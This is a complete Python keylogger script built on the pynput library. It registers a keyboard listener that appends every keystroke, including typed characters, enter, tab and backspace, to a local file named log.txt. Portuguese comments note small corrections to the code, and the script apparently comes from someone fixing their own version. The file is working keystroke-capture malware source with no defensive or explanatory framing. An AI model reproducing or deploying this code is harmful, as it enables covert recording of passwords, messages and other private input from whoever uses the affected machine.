from pynput import keyboard

IGNORE = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:  # Corrigido o nome do erro
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" [BACKSPACE] ")  # Melhor identificar backspace
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORE:  # Corrigido o nome da constante
                pass
            else:
                f.write(f" [{key}] ")

# O listener deve estar FORA da função, no nível principal
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
